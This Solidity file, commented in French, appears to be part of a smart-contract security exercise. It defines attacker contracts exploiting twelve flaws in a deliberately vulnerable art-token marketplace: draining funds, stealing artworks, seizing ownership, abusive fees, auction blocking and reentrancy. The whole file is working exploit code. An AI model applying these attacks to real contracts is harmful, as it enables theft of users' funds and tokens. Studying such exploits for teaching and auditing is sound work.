// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {ArtToken} from "./ArtToken_vulnerable.sol";

// Attaques F1 a F7, F10 et F11 (ce contrat ACCEPTE l'Ether)
contract AttaquantPrincipal {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    receive() external payable {}

    // F1 : retirer tous les fonds de la plateforme
    function f1_viderFonds() external {
        market.retirerFondsPlateforme();
    }

    // F2 : mettre en vente l'oeuvre d'autrui a 1 wei puis l'acheter
    function f2_vendreOeuvreDesAutres(uint id) external payable {
        market.mettreEnVente(id, 1);
        market.acheterOeuvre{value: 1}(id);
    }

    // F3 : acheter et recuperer la part du vendeur
    function f3_acheterRembourse(uint id) external payable {
        market.acheterOeuvre{value: msg.value}(id);
    }

    // F4 : s'approprier une oeuvre gratuitement
    function f4_volerOeuvre(uint id) external {
        market.transfererOeuvre(id, address(this));
    }

    // F5 : bloquer les achats avec des frais de 200 %
    function f5_bloquerVentes() external {
        market.modifierFrais(200);
    }

    // F6 : devenir proprietaire de la plateforme
    function f6_prendrePlateforme() external {
        market.modifierProprietaire(address(this));
    }

    // F7 : redevance de 200 % sur une oeuvre mise aux encheres
    function f7_redevanceAbusive() external returns (uint id) {
        id = market.creerOeuvre("piege", 200);
        market.lancerEnchere(id, 0, 1);
    }

    // F10 : lancer une enchere puis transferer l'oeuvre pendant celle-ci
    function f10_preparer() external returns (uint id) {
        id = market.creerOeuvre("art", 10);
        market.lancerEnchere(id, 0, 1);
    }

    function f10_transferer(uint id, address nouveau) external {
        market.transfererOeuvre(id, nouveau);
    }

    // F11 : encherir sur sa propre oeuvre
    function f11_autoEnchere() external payable returns (uint id) {
        id = market.creerOeuvre("art", 10);
        market.lancerEnchere(id, 0, 1);
        market.placerOffre{value: msg.value}(id);
    }
}

// Attaques F8 et F9 : pas de receive(), ce contrat REFUSE l'Ether
contract Attaquant {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    // F8
    function bloquerEnchere(uint id) external payable {
        market.placerOffre{value: msg.value}(id);
    }

    // F9
    function piegerEnchere() external {
        uint id = market.creerOeuvre("piege", 10);
        market.lancerEnchere(id, 0, 1);
    }
}

// Attaque F12 : rappelle le marche pendant la reception d'argent
contract AttaquantReentrance {
    ArtToken market;

    constructor(ArtToken _market) {
        market = _market;
    }

    function acheter() external payable {
        market.acheterOeuvre{value: msg.value}(1);
    }

    receive() external payable {
        market.mettreEnVente(1, 1);
    }
}
